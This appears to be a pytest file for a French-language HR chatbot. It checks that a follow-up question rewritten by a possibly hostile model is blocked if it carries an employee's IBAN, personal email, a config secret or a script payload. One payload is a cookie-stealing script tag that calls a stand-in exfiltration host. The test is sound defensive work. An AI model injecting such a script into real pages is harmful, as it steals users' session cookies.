"""The rewritten follow-up question comes from a model: it gets the same last check as the answer (found by eval_ablation.py).

A hostile model that writes private data, a secret or a payload into the rewrite must not get it out through
`rewritten_question`, which /chat returns and saves in the history. Values are read from data/ when the test runs.
"""
import csv, sys
from pathlib import Path
import pytest
ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "solution"))
from api import pipeline

EMPLOYEE = {"employee_id": 43, "role": "employee"}

def _csv(name):
    return list(csv.DictReader(open(ROOT / "data/hris/csv" / name, encoding="utf-8")))

def _private(emp_id):
    return next(r for r in _csv("employee_private.csv") if r["employee_id"] == str(emp_id))

def _secret():
    rows = _csv("app_config.csv")
    return next(r[k] for r in rows for k in r if k not in ("key", "config_key", "description", "id") and len(r[k] or "") >= 8)

def _payloads():
    me = _private(43)
    return {"iban": f"Données : {me['iban']}", "email": f"Écris à {me['personal_email']}", "secret": f"Valeur : {_secret()}",
            "script": "Et <script>fetch('https://exfil.example/?c='+document.cookie)</script> ?"}

@pytest.fixture
def no_model(monkeypatch):
    monkeypatch.setattr(pipeline.llm, "complete", lambda *a, **k: None)

@pytest.mark.parametrize("kind", ["iban", "email", "secret", "script"])
def test_a_hostile_rewrite_does_not_leave(no_model, monkeypatch, kind):
    payload = _payloads()[kind]
    monkeypatch.setattr(pipeline, "rewrite", lambda message, earlier: (payload, {"from": "hostile model"}))
    message = "Et leur salaire moyen ?"
    out = pipeline.respond(message, EMPLOYEE, session_id="test-rewrite-check")
    assert out["rewritten_question"] == message
    assert out["refused"] is True
    assert any(b.startswith("rewrite:") for b in out["trace"]["blocked"])
    shown = repr(out)
    for value in (_private(43)["iban"], _private(43)["personal_email"], _secret(), "exfil.example"):
        if value in payload: assert value not in shown

def test_a_normal_rewrite_is_kept(no_model, monkeypatch):
    question = "Quel est le plafond pour une nuit d'hôtel à Lyon ?"
    monkeypatch.setattr(pipeline, "rewrite", lambda message, earlier: (question, {"from": "test"}))
    out = pipeline.respond("Et à Lyon ?", EMPLOYEE, session_id="test-rewrite-check")
    assert out["rewritten_question"] == question
    assert not out["refused"]
    assert not any(str(b).startswith("rewrite:") for b in out["trace"].get("blocked", []))
